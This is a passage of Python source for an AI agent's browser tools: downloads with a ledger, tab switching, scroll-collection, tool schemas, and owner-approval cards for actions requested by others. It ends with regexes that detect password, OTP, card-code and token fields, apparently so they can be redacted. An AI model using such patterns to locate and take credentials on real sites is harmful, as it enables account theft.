        lines.append(
            f"The click itself never reached the page — the "
            f"{result['started_by']} probe started this download."
        )
    if result.get("window_not_painted"):
        lines.append(
            "The click was delivered as a DOM event. " + _WINDOW_NOT_PAINTED
        )
    if note:
        lines.append(f"Your note: {note}")

    record = {
        "saved_at": datetime.now(timezone.utc).isoformat(),
        "saved_path": shown,
        "bytes": result["size"],
        "sha256": result["sha256"],
        "detected_type": detected,
        "suggested_filename": result.get("suggested") or "",
        "url": result.get("source_url") or "",
        "page_url": result.get("page_url") or "",
        "page_title": _one_line(result.get("page_title") or ""),
        "note": note,
    }
    ledger_error = _append_download_record(directory, record)
    if ledger_error:
        lines.append(
            f"⚠️ The file is saved, but {DOWNLOAD_LEDGER_NAME} could not be "
            f"written: {ledger_error}"
        )
    total, today = _download_ledger_tally(directory)
    lines.append(
        f"{DOWNLOAD_LEDGER_NAME} in that folder now holds {total} record(s), "
        f"{today} of them saved today (UTC)."
    )
    return "\n".join(lines)


@_reports_late_results
@_reevaluates_mark
async def browser_download(
    ctx: ToolContext,
    ref_or_selector: str,
    directory: str = _DOWNLOAD_DIR_DEFAULT,
    timeout_seconds: int = _DOWNLOAD_TIMEOUT_DEFAULT,
    note: str = "",
) -> str:
    """Click an element and save the file it downloads into the agent's
    sandbox, or into an extended path the firewall grants it. Answers with
    where it landed, what the bytes say it is, its size and its sha256 —
    never its content."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    room = _room_login_refusal(ctx, "browser_download", session)
    if room:
        return room
    try:
        target_dir = _resolve_download_dir(ctx, directory)
    except (PermissionError, ValueError, OSError) as e:
        return f"⚠️ Download directory refused: {e}"
    timeout_ms = max(1, min(int(timeout_seconds), _DOWNLOAD_TIMEOUT_MAX)) * 1000
    note = _one_line(note or "", _DOWNLOAD_NOTE_LIMIT)
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            result = await _run_in_session(
                session, "download",
                ref_or_selector, str(target_dir), timeout_ms,
                _timeout=timeout_ms / 1000 + _DOWNLOAD_SAVE_TIMEOUT_SEC,
            )
        except ValueError as e:
            return f"⚠️ {e}"
        except Exception as e:
            log.warning(
                "download failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Download failed: {type(e).__name__}: {e}"
    return _download_answer(ctx, target_dir, result, note)


@_reports_late_results
@_reevaluates_mark
async def browser_switch_tab(ctx: ToolContext, index: int) -> str:
    """Switch the active page to tab at `index` in the browser
    context (0-based)."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    # Another tab of a window logged in as the owner is the owner's page too: its
    # address is a read (Zcode #71), refused like browser_snapshot's.
    refusal = await _owner_page_read_refusal(ctx, session, "browser_switch_tab")
    if refusal:
        return refusal
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            new_page = await _run_in_session(session, "switch_tab", index)
        except Exception as e:
            log.warning(
                "switch tab failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Switch tab failed: {type(e).__name__}: {e}"
    late = await _owner_page_read_refusal(ctx, session, "browser_switch_tab")
    if late:
        return late
    try:
        url = new_page.url
    except Exception:
        url = "<unknown>"
    return f"Switched to tab {index} ({url})"


COLLECT_LIMIT_DEFAULT = 40
COLLECT_LIMIT_MAX = 200
# What the header, the window line and the next-call hint need, so the items
# get the rest of the tool-result cap instead of being cut by it.
_COLLECT_ANSWER_MARGIN = 3000
_COLLECT_TEXT_LIMIT = 300


def _collect_item_line(number: int, item: dict) -> str:
    """One item on one line, its link first.

    The link leads because it is the part that cannot be recovered: a shape
    that printed each item's text above its own link lost every link below a
    cut and kept every title, which reads as a complete list of titles.
    """
    fields: List[str] = []
    href = str(item.get("href") or "")
    if href:
        fields.append(href)
    text = _one_line(str(item.get("text") or ""), _COLLECT_TEXT_LIMIT)
    if text:
        fields.append(text)
    for key, value in item.items():
        if key in ("href", "text"):
            continue
        fields.append(f"{key}={_one_line(str(value), _COLLECT_TEXT_LIMIT)}")
    return f"{number}. " + " | ".join(fields)


def _collect_window(
    items: List[dict], offset: int, limit: int, budget: int,
) -> Tuple[List[str], int]:
    """The lines that fit, and the offset the next call starts at.

    Two bounds: `limit` is what the caller asked for, `budget` is what a tool
    result can carry — so a page of long titles returns fewer items rather
    than a window something downstream cuts. At least one line always comes
    back, otherwise a single oversized item would stall the walk.
    """
    lines: List[str] = []
    spent = 0
    index = offset
    while index < len(items) and len(lines) < limit:
        line = _collect_item_line(index + 1, items[index])
        if lines and spent + len(line) + 1 > budget:
            break
        lines.append(line)
        spent += len(line) + 1
        index += 1
    return lines, index


def _collect_window_line(
    items: List[dict], offset: int, next_offset: int, limit: int,
    container: str, item_selector: str, cap: int,
) -> str:
    """Which items these are, out of how many, and the call that gets the
    rest. Stated always: an answer that shows part of a list and says nothing
    is read as the whole list."""
    held = len(items)
    if not held:
        return "No items to show."
    if offset >= held:
        return (
            f"offset={offset} is past the end — items 1–{held} of {held} are "
            f"in hand; call again with a smaller offset."
        )
    line = f"items {offset + 1}–{next_offset} of {held}"
    shown = next_offset - offset
    if shown < min(limit, held - offset):
        line += (
            f" (this window stopped at {shown} items to stay under the "
            f"{cap}-char tool-result cap)"
        )
    if next_offset < held:
        line += (
            f" — {held - next_offset} more; next: browser_collect("
            f'container="{container}", item_selector="{item_selector}", '
            f"offset={next_offset})"
        )
    else:
        line += " — this is the last window"
    return line


@_reports_late_results
async def browser_collect(
    ctx: ToolContext,
    container: str,
    item_selector: str,
    extract: list[str] | None = None,
    max_scrolls: int = 30,
    scroll_pause_ms: int = 1000,
    dedup_by: str = "text",
    offset: int = 0,
    limit: int | None = None,
) -> str:
    """Scroll a container and collect all matching items via CSS selectors.
    Returns one line per item, the link first, in windows of `limit` starting
    at `offset`, and always says which items those are out of how many."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    # It reads the page as browser_snapshot does, so it refuses as that one does (Zcode #71).
    refusal = await _owner_page_read_refusal(ctx, session, "browser_collect")
    if refusal:
        return refusal
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            result = await _run_in_session(
                session, "collect",
                container, item_selector, extract or ["text"],
                max_scrolls, scroll_pause_ms, dedup_by,
            )
        except Exception as e:
            log.warning(
                "collect failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Collect failed: {type(e).__name__}: {e}"
    late = await _owner_page_read_refusal(ctx, session, "browser_collect")
    if late:
        return late
    from ..loop import TOOL_RESULT_CHAR_CAP as cap
    if isinstance(result, dict) and result.get("error"):
        return f"⚠️ {result['error']}"
    total = result.get("total", 0)
    scrolls = result.get("scrolls_done", 0)
    header = f"Collected {total} items ({scrolls} scrolls)"
    # Say which of the three exits happened. "Collected 120 items (30 scrolls)"
    # read the same whether the list had ended or the budget had, and only one
    # of those means the collection is complete.
    reason = result.get("stop_reason")
    if reason == "list_exhausted":
        header += " — list exhausted, this is the whole list"
    elif reason == "scroll_budget_exhausted":
        idle = result.get("consecutive_empty") or 0
        if idle:
            header += (
                f" — stopped at the max_scrolls={result.get('max_scrolls', scrolls)} budget,"
                f" and the last {idle} scroll(s) added nothing: the page may have no more"
                " to load, in which case raising max_scrolls changes nothing"
            )
        else:
            header += (
                f" — INCOMPLETE: stopped at the max_scrolls={result.get('max_scrolls', scrolls)}"
                " budget while the list was still growing; raise max_scrolls to collect more"
            )
    elif reason in ("time_budget", "abandoned"):
        why = (
            f"the {result.get('time_budget_s', _COLLECT_TIME_BUDGET):g}s time budget"
            if reason == "time_budget" else "the call being abandoned"
        )
        header = (
            f"INCOMPLETE: stopped after {scrolls} scrolls on {why}; "
            f"partial: {total} items"
        )
    elif reason:
        header += f" — INCOMPLETE: scrolling stopped early ({reason})"
    if result.get("warning"):
        header += f"\n⚠️ {result['warning']}"
    if result.get("unpainted_scrolls"):
        header += (
            f"\nwindow not repainting (rAF {result.get('raf_min')}/s at the "
            f"lowest): {result['unpainted_scrolls']} of {scrolls} scrolls used "
            "scrollBy only"
        )

    items = result.get("items") or []
    offset = max(0, int(offset or 0))
    limit = (
        COLLECT_LIMIT_DEFAULT if limit is None
        else max(1, min(int(limit), COLLECT_LIMIT_MAX))
    )
    lines, next_offset = _collect_window(
        items, offset, limit, cap - _COLLECT_ANSWER_MARGIN,
    )
    window = _collect_window_line(
        items, offset, next_offset, limit, container, item_selector, cap,
    )
    body = "\n".join(lines)
    return f"{header}\n{window}\n\n{body}" if body else f"{header}\n{window}"


@_reports_late_results
async def browser_close(ctx: ToolContext) -> str:
    """Close the active browser session and free Camoufox resources."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            await _run_in_session(session, "close")
        except Exception as e:
            log.warning(
                "close failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Close failed: {type(e).__name__}: {e}"
    _session_locks.pop(agent_id, None)
    answer = "Browser session closed"
    # The close-time snapshot is the last one a window gets, so a refusal
    # here is the person's last chance to hear about it. This is the close
    # with a tool result to say it in; a close nobody asked for (idle sweep,
    # window gone) has only the audit row.
    declined = getattr(session, "_last_writeback_decline", None)
    # The site of a window logged in as the owner is not named in a room with another
    # person's node (Anti #127); the window is closed all the same.
    if declined and not _room_login_refusal(ctx, "browser_close", session):
        answer += _sign_in_not_saved_notice(session._etld1 or "", declined)
    return answer


def get_tools() -> List[ToolEntry]:
    """Export browser tools for registry."""
    # The descriptions state the cap a tool result is trimmed to. Quoted as a
    # literal they would go on saying 15000 after the cap moved, and a tool
    # description is what the model plans against.
    from ..loop import TOOL_RESULT_CHAR_CAP as cap

    return [
        ToolEntry(
            name="browse_page",
            schema={
                "name": "browse_page",
                "description": f"Fetch a web page and extract content as structured markdown. Preserves headings, lists, tables, and links. Use size presets to control output length: s=5K, m=10K (default), l=25K, f=full. A tool result is cut again at {cap} chars before it reaches you, so for a long page pass save_to=<filename>: the whole markdown is written there and read_file(offset=, limit=) pages through it. Set use_auth=<domain> to fetch authenticated content using the cookies stored for that site. Set keep_open=true for a VISIBLE browser window: it opens with the cookies stored for the site of this URL, goes anywhere, and what it holds for that site is saved as it goes — while the window is open, not only at your next call — so a sign-in the person makes in it is stored for that site and used again by your browser tools. A window left part-way through a sign-in saves what it has, which is the site's anonymous cookies. Other sites the window visits are not saved, and no tool outside the browser gets these cookies. The one write that is refused is a snapshot holding nothing usable for the site, so a stored session is never replaced by nothing; the set it displaced is kept one generation back. Without keep_open the fetch runs in a background browser that reaches only the site and the hosts its manifest names, and it is refused outright when no session is stored — because a login page fetched into a window nobody can see helps nobody. When a visible page asks for a sign-in, say so in the chat and wait for the person.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "url": {
                            "type": "string",
                            "description": "URL to fetch"
                        },
                        "size": {
                            "type": "string",
                            "description": "Output size preset: s (5K summary), m (10K default), l (25K deep), f (full)",
                            "default": "m",
                            "enum": ["s", "m", "l", "f"]
                        },
                        "use_auth": {
                            "type": "string",
                            "description": "Optional auth domain (eg 'example.com'). When set, the page is fetched using the cookies stored for that site in the agent's encrypted vault. The URL must be within the same eTLD+1 as use_auth (subdomains allowed). Without keep_open the call is refused when no session is stored for the site."
                        },
                        "keep_open": {
                            "type": "boolean",
                            "description": "When true, the page loads in a VISIBLE Camoufox window that stays open after the fetch returns, and that window is ungated — it may follow the site wherever it goes, including to identity providers, because a person can see it. Works on both the anonymous and use_auth paths, and the window is scoped to the registrable domain of the URL it was opened on: it opens with that site's stored cookies, later keep_open calls for the same site and the browser_* tools reuse it, and a keep_open call for a different site replaces it. Use it whenever a site may ask for a sign-in: the person logs in there by hand while you wait, and their session for that site is stored as they do it — while the window stays open — and used again by your browser tools. Window stays open until DPC restart, an explicit browser_close call, or the person closes it.",
                            "default": False
                        },
                        "verify": {
                            "type": "boolean",
                            "description": "When true, also render the page in a real browser and report how many characters JS produced against the static fetch. Costs a browser launch (~7-10s). Use when the response says the page runs JS and you need to know whether anything is missing — a static fetch cannot establish that a page has no more content.",
                            "default": False
                        },
                        "save_to": {
                            "type": "string",
                            "description": "Write the page's whole markdown to this file (relative names land in the agent sandbox) and name it in the header. The answer's body is unchanged — the file is the part that survives the tool-result cap, and read_file reads it with offset/limit. Use it for anything long enough that the size preset or the cap would cut."
                        }
                    },
                    "required": ["url"]
                }
            },
            handler=browse_page,
            # 60s is too tight for the use_auth path: that goes through
            # Camoufox launch + goto (wait_until=domcontentloaded, ~2s typical,
            # 60s cap) + _wait_for_content_stable (10s, non-fatal) + optional
            # T9 popup-fallback (5min user-interaction timeout per Q4) +
            # trafilatura conversion. Worst case: ~5min popup + 30s
            # Camoufox + small overhead. 360s gives a 30s buffer over the
            # 5-min popup deadline so the user always has the full 5 min.
            # Anonymous browse_page (without use_auth) returns in <10s so
            # the higher cap doesn't slow that path down.
            timeout_sec=360,
            default_enabled=False,
        ),

        ToolEntry(
            name="fetch_json",
            schema={
                "name": "fetch_json",
                "description": (
                    "Fetch JSON data from a URL API endpoint. Documents larger"
                    " than 10000 characters come back one window at a time; the"
                    " response states the total size and the offset of the next"
                    " window. Each window is a fresh request to the server."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "url": {
                            "type": "string",
                            "description": "URL to fetch JSON from"
                        },
                        "offset": {
                            "type": "integer",
                            "description": (
                                "First character of the document to return"
                                " (default 0). Use the offset the previous"
                                " response named to read the next window."
                            )
                        },
                        "limit": {
                            "type": "integer",
                            "description": (
                                "Characters to return in this window"
                                " (default 10000)."
                            )
                        }
                    },
                    "required": ["url"]
                }
            },
            handler=fetch_json,
            timeout_sec=30,
            default_enabled=False,
        ),


        ToolEntry(
            name="check_url",
            schema={
                "name": "check_url",
                "description": "Check if a URL is accessible and measure response time",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "url": {
                            "type": "string",
                            "description": "URL to check"
                        }
                    },
                    "required": ["url"]
                }
            },
            handler=check_url,
            timeout_sec=15,
            default_enabled=False,
        ),

        ToolEntry(
            name="search_web",
            schema={
                "name": "search_web",
                "description": "Search the web using multiple engines (duckduckgo, bing, brave, google, yandex, mojeek, yahoo, wikipedia). Returns title + URL + snippet for each result. Use backend='auto' for automatic fallback across engines.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "query": {
                            "type": "string",
                            "description": "Search query"
                        },
                        "max_results": {
                            "type": "integer",
                            "description": "Maximum number of results",
                            "default": 5,
                            "minimum": 1,
                            "maximum": 20
                        },
                        "backend": {
                            "type": "string",
                            "description": "Search backend: auto, duckduckgo, bing, brave, google, yandex, mojeek, yahoo, wikipedia",
                            "default": "auto"
                        }
                    },
                    "required": ["query"]
                }
            },
            handler=search_web_ddgs,
            timeout_sec=30,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_snapshot",
            schema={
                "name": "browser_snapshot",
                "description": "Return the current page's accessibility-tree snapshot annotated with @eN ref IDs on every interactive element. Primary inspection surface for the agent — pass refs back to browser_click / browser_fill / browser_wait_for. Snapshots above the agent's configured threshold are summarized via the agent's snapshot summarization LLM (falls back to line-based truncation). Set raw=true to skip summarization and return the full unsummarized tree (useful for large lists where summarization loses items).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "raw": {
                            "type": "boolean",
                            "description": "Skip LLM summarization, return full accessibility tree as-is",
                            "default": False,
                        },
                    },
                },
            },
            handler=browser_snapshot,
            timeout_sec=60,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_navigate",
            schema={
                "name": "browser_navigate",
                "description": "Navigate the active browser session to URL within the agent's authorized auth domains. Returns the post-navigation accessibility snapshot inline (no follow-up browser_snapshot call needed in the common case).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "url": {"type": "string", "description": "URL to navigate to"},
                    },
                    "required": ["url"],
                },
            },
            handler=browser_navigate,
            timeout_sec=60,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_scroll",
            schema={
                "name": "browser_scroll",
                "description": "Scroll the active browser page up or down by a pixel amount.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "direction": {"type": "string", "enum": ["up", "down"], "default": "down"},
                        "amount": {"type": "integer", "default": 500},
                    },
                },
            },
            handler=browser_scroll,
            # A scroll on a lazy-loading page waits for what the scroll starts
            # loading, and Playwright's own defaults are higher than this cap
            # was — so the harness gave up first and reported TOOL_TIMEOUT
            # instead of whatever went wrong. 60s is what the other tools that
            # drive this browser already use.
            timeout_sec=60,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_click",
            schema={
                "name": "browser_click",
                "description": "Click an element. Accepts a @eN ref ID from the last browser_snapshot or a CSS selector (fallback when refs are unavailable, e.g. shadow DOM).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "ref_or_selector": {"type": "string", "description": "@eN ref or CSS selector"},
                        "timeout": {"type": "integer", "default": 30000},
                    },
                    "required": ["ref_or_selector"],
                },
            },
            handler=browser_click,
            timeout_sec=_CLICK_TOOL_TIMEOUT_SEC,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_fill",
            schema={
                "name": "browser_fill",
                "description": "Type text into an input element. Accepts a @eN ref ID or CSS selector. The text value is NOT recorded in the audit log — only its length.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "ref_or_selector": {"type": "string", "description": "@eN ref or CSS selector"},
                        "text": {"type": "string", "description": "Text to type"},
                    },
                    "required": ["ref_or_selector", "text"],
                },
            },
            handler=browser_fill,
            timeout_sec=_FILL_TOOL_TIMEOUT_SEC,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_select",
            schema={
                "name": "browser_select",
                "description": (
                    "Choose one option of a native <select> — the one control"
                    " browser_click and browser_fill cannot work: a closed"
                    " native dropdown draws its options outside the page, so a"
                    " click on an option matches nothing, and fill only types"
                    " into text fields. Call browser_snapshot first and pass"
                    " the @eN ref of the combobox. Give exactly one of value"
                    " (the option's value attribute), label (its visible text)"
                    " or index (0-based over every option in document order,"
                    " the same list the snapshot counts in '(N options)')."
                    " Playwright's select_option does the choosing, so the"
                    " page's own input and change handlers fire — including one"
                    " that navigates. The answer names the option now selected"
                    " and says whether the page URL changed; the form is NOT"
                    " submitted, so click its submit button after this. Native"
                    " <select> only: a dropdown built from divs is driven with"
                    " browser_click, and a <select multiple> is refused. For a"
                    " select the snapshot treats as a secret field — a card"
                    " number, a card expiry, a security code — the value is"
                    " still set, but the answer repeats no label, no value and"
                    " no option list."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "ref_or_selector": {
                            "type": "string",
                            "description": "@eN ref from the last browser_snapshot, or a CSS selector",
                        },
                        "value": {
                            "type": "string",
                            "description": "The value attribute of the option to choose",
                        },
                        "label": {
                            "type": "string",
                            "description": "The visible text of the option to choose",
                        },
                        "index": {
                            "type": "integer",
                            "description": "0-based position of the option among all the options of this select",
                        },
                    },
                    "required": ["ref_or_selector"],
                },
            },
            handler=browser_select,
            timeout_sec=45,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_wait_for",
            schema={
                "name": "browser_wait_for",
                "description": "Wait for an element to become visible. Accepts a @eN ref ID or CSS selector.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "ref_or_selector": {"type": "string", "description": "@eN ref or CSS selector"},
                        "timeout": {"type": "integer", "default": 30000},
                    },
                    "required": ["ref_or_selector"],
                },
            },
            handler=browser_wait_for,
            timeout_sec=_WAIT_FOR_TOOL_TIMEOUT_SEC,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_extract",
            schema={
                "name": "browser_extract",
                "description": "Return the current page's full HTML. Fallback inspection surface when the accessibility-tree snapshot is insufficient (canvas elements, shadow DOM, missing ARIA labels).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "save_to": {
                            "type": "string",
                            "description": f"Write the whole HTML to this file (relative names land in the agent sandbox) and name it in the header. Raw HTML is the largest thing these tools return; without this the answer is cut at {cap} chars with no way to read the rest."
                        }
                    },
                },
            },
            handler=browser_extract,
            timeout_sec=30,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_screenshot",
            schema={
                "name": "browser_screenshot",
                "description": "Capture a PNG screenshot of the active page. Saved under the agent's own screenshots/ folder; the relative path is returned. The folder is capped at 50 files (LRU eviction).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "full_page": {"type": "boolean", "default": False, "description": "Capture full scrollable page vs viewport only"},
                    },
                },
            },
            handler=browser_screenshot,
            timeout_sec=30,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_download",
            schema={
                "name": "browser_download",
                "description": (
                    "Click an element that downloads a file and save the file"
                    " into the agent's own sandbox, or into a folder the"
                    " firewall grants it — see `directory`. Call"
                    " browser_snapshot first"
                    " and pass the @eN ref of the download link. The answer"
                    " gives the path, the size, the sha256 and what the FIRST"
                    " BYTES say the file is (pdf, djvu, zip container, rar, 7z,"
                    " gzip, ole, html, markup, unknown) — when that contradicts"
                    " the extension the first line says so, and a site that"
                    " answered with a login or error page instead of the file is"
                    " reported as 'this is an HTML page, not a file'. The file is"
                    " never opened beyond its header, never parsed and never run."
                    " Every saved file gets one line in downloads.jsonl beside"
                    " the files, and the answer ends with how many records that"
                    " folder holds and how many were saved today: some sites"
                    " charge per download — the count is here so you can keep the"
                    " budget."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "ref_or_selector": {
                            "type": "string",
                            "description": "@eN ref from the last browser_snapshot, or a CSS selector",
                        },
                        "directory": {
                            "type": "string",
                            "description": f"Folder to save into. A relative path resolves inside the agent sandbox, relative to the agent root (default '{_DOWNLOAD_DIR_DEFAULT}'); one that climbs out of the sandbox with '..' is refused. An absolute path is accepted only where Agent Permissions → Extended Paths grants this agent write access to it, and refused anywhere else.",
                            "default": _DOWNLOAD_DIR_DEFAULT,
                        },
                        "timeout_seconds": {
                            "type": "integer",
                            "description": f"How long to wait for the download to START after the click (default {_DOWNLOAD_TIMEOUT_DEFAULT}, max {_DOWNLOAD_TIMEOUT_MAX}). A real site can lead through two navigations and a host probe first. It does NOT bound the transfer — that is allowed for separately, so a big file is not cut off — and raising it helps only when the site is slow to begin. If nothing starts you get a message naming both URLs and the tab count, not a hang.",
                            "default": _DOWNLOAD_TIMEOUT_DEFAULT,
                        },
                        "note": {
                            "type": "string",
                            "description": "Free text stored with this file in downloads.jsonl — a title, a catalogue id, why you fetched it. One line.",
                        },
                    },
                    "required": ["ref_or_selector"],
                },
            },
            handler=browser_download,
            # Above the longest wait the session call itself can make, so the
            # answer is a sentence and not TOOL_TIMEOUT — see the constant.
            timeout_sec=_DOWNLOAD_TOOL_TIMEOUT_SEC,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_switch_tab",
            schema={
                "name": "browser_switch_tab",
                "description": "Switch the active page to the tab at `index` (0-based) in the browser context.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "index": {"type": "integer", "description": "0-based tab index"},
                    },
                    "required": ["index"],
                },
            },
            handler=browser_switch_tab,
            timeout_sec=10,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_collect",
            schema={
                "name": "browser_collect",
                "description": f"Scroll a container and collect all matching items. Use CSS selectors for container and items (discover them from browser_snapshot's scrollable-container hints or browser_extract's raw HTML). Scrolls the container, extracts items matching item_selector, deduplicates, and repeats until no new items appear or max_scrolls is reached. Ideal for infinite-scroll lists (orders, search results, product catalogs). Pass extract=[\"text\",\"href\"] to get the links — one item per line with its link first, so nothing separates an item from its URL. The whole list is collected in one pass and handed back one window at a time: the answer states `items X-Y of N` and, while items remain, the exact next call to make (offset=Y). Do NOT repeat the same call to see more — walk with offset, which is also the only thing that changes between windows.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "container": {
                            "type": "string",
                            "description": "CSS selector of the scrollable container element",
                        },
                        "item_selector": {
                            "type": "string",
                            "description": "CSS selector for individual items within the container",
                        },
                        "extract": {
                            "type": "array",
                            "items": {"type": "string"},
                            "description": "Attributes to extract from each item: 'text' (textContent), 'href' (link URL), 'html' (innerHTML), or any data-* / HTML attribute name",
                            "default": ["text"],
                        },
                        "max_scrolls": {
                            "type": "integer",
                            "description": "Maximum scroll iterations before stopping",
                            "default": 30,
                        },
                        "scroll_pause_ms": {
                            "type": "integer",
                            "description": "Milliseconds to wait between scrolls for content to load",
                            "default": 5000,
                        },
                        "dedup_by": {
                            "type": "string",
                            "description": "Which extracted attribute to use for deduplication",
                            "default": "text",
                        },
                        "offset": {
                            "type": "integer",
                            "description": "First item of the collected list to show (0-based). Use the offset the previous answer named.",
                            "default": 0,
                        },
                        "limit": {
                            "type": "integer",
                            "description": f"Items per window (default {COLLECT_LIMIT_DEFAULT}, max {COLLECT_LIMIT_MAX}). A window also stops early when the lines would outgrow the tool-result cap, and says so.",
                            "default": COLLECT_LIMIT_DEFAULT,
                        },
                    },
                    "required": ["container", "item_selector"],
                },
            },
            handler=browser_collect,
            timeout_sec=120,
            default_enabled=False,
        ),

        ToolEntry(
            name="browser_close",
            schema={
                "name": "browser_close",
                "description": "Close the active browser session and free Camoufox resources. The next browse_page(keep_open=true) call opens a fresh session.",
                "parameters": {
                    "type": "object",
                    "properties": {},
                },
            },
            handler=browser_close,
            timeout_sec=30,
            default_enabled=False,
        ),
    ]


# ADR-053: the browser actions ask the owner when someone else asked for the turn; the tools
# that only read (snapshot, screenshot, extract, wait_for, scroll, collect, switch_tab,
# close) do not (Mike's answer to Q3, #138).
BROWSER_ACTION_TOOLS = ("browser_navigate", "browser_click", "browser_fill", "browser_select",
                        "browser_download")

# The plain web fetchers send a URL the model chose out of this node (Zcode's review: a way
# out for what the turn has read). Mike decided at AI Studio group #148 (2026-11-25) that on
# a foreign request they ask the owner too: browse_page without the owner's login,
# fetch_json, check_url, search_web. One switch, so the decision is one line.
CARD_FOR_PLAIN_WEB_FETCH = True
PLAIN_WEB_FETCH_TOOLS = ("fetch_json", "check_url", "search_web")


def _browse_page_approval(ctx: ToolContext, args: Dict[str, Any]):
    """browse_page with the owner's login (`use_auth`) acts as the owner on that site, and
    `save_to` writes a file: both ask (Zcode's review, P1). A plain fetch asks only when
    CARD_FOR_PLAIN_WEB_FETCH is on."""
    from ..owner_approval import Ask, Exempt, clip
    url = str(args.get("url") or "")
    if args.get("use_auth"):
        return Ask(clip(f"open {url} logged in as the owner ({args.get('use_auth')})"
                        + (f" and save it to {args.get('save_to')}" if args.get("save_to") else "")))
    if args.get("save_to"):
        return Ask(clip(f"open {url} and save it to {args.get('save_to')}"))
    if CARD_FOR_PLAIN_WEB_FETCH:
        return Ask(clip(f"open {url}"))
    return Exempt("a plain fetch without the owner's login (CARD_FOR_PLAIN_WEB_FETCH is off)")


UNKNOWN_DESTINATION = "destination unknown (script)"
_CARD_HREF_LIMIT = 220
_CARD_TEXT_LIMIT = 120
_DESTINATION_READ_SEC = 8


def _read_destination(ctx: ToolContext, ref: str, intent: str) -> Tuple[str, Optional[dict]]:
    """(the page's URL, what the element would lead to) for an approval card, read from the
    open page without acting. The card is built on a worker thread with no event loop, so the
    read goes straight to the session's own thread. Anything that cannot be read gives
    (url or "", None): the card then says the destination is unknown."""
    session = _get_session_or_error(ctx.agent_root.name)
    if session is None:
        return "", None
    page = ""
    try:
        executor = session._get_executor()
        page = str(executor.submit(session.page_url).result(timeout=_DESTINATION_READ_SEC) or "")
        info = executor.submit(session.action_destination, ref, intent).result(
            timeout=_DESTINATION_READ_SEC)
        return page, (info if isinstance(info, dict) and info else None)
    except Exception as e:
        log.info("card: destination of %s not read: %s: %s", ref, type(e).__name__,
                 str(e).split(chr(10))[0])
        return page, None


def _destination_words(page_url: str, info: Optional[dict], intent: str) -> str:
    """The card's sentence for where an action leads (Zcode #184 P3)."""
    from ..owner_approval import clip
    if not info:
        return UNKNOWN_DESTINATION
    here = _origin_of(page_url or info.get("page"))
    kind = info.get("kind")

    def _where(url: str, by: str = "") -> str:
        there = _web_origin_of(url)
        shown = clip(url, _CARD_HREF_LIMIT) + by
        if there is None:
            # data:, blob:, javascript: or an address that cannot be read (Zcode #191 P4)
            return f"{clip(url, _CARD_HREF_LIMIT) or '(no address)'}{by} - {NON_WEB_DESTINATION}"
        return shown + (" (the same origin as the page)" if there == here
                        else f" (ANOTHER origin than the page: {there})")

    if kind == "link":
        new_tab = " in a new tab" if info.get("target") == "_blank" else ""
        return f"leads to the link {_where(str(info.get('href') or ''))}{new_tab}"
    if kind == "form":
        method = str(info.get("method") or "get").upper()
        action = _where(str(info.get("action") or ""), f" by {method}")
        if intent == "click":
            return f"submits the form to {action}"
        extra = " and its onchange script may submit it" if info.get("onchange") else ""
        return f"a field of a form that posts to {action}{extra}"
    if kind == "noform":
        return "a field that is not inside a form"
    return UNKNOWN_DESTINATION


def _browser_click_approval(ctx: ToolContext, args: Dict[str, Any]):
    """browser_click: the card names where the click leads, or says it cannot tell."""
    from ..owner_approval import Ask, clip
    ref = str(args.get("ref_or_selector") or "")
    page, info = _read_destination(ctx, ref, "click")
    return Ask(clip(f"click {ref}: {_destination_words(page, info, 'click')}"
                    f" [on page {clip(page, _CARD_HREF_LIMIT) or 'unknown'}]"))


_BROWSER_SECRET_NAME_RE = re.compile(
    r"(?<![a-z0-9])(otp|pin|csc|ssn|cvv|cvc|2fa|mfa|tan)(?![a-z])"
    r"|passw|pwd|passcode|passphrase|secret|token|api.?key"
    r"|one.?time|security.?code|verification.?code|verify.?code",
    re.IGNORECASE,
)
_BROWSER_SECRET_SELECTOR_RE = re.compile(
    r"type\s*=\s*['\"]?password"
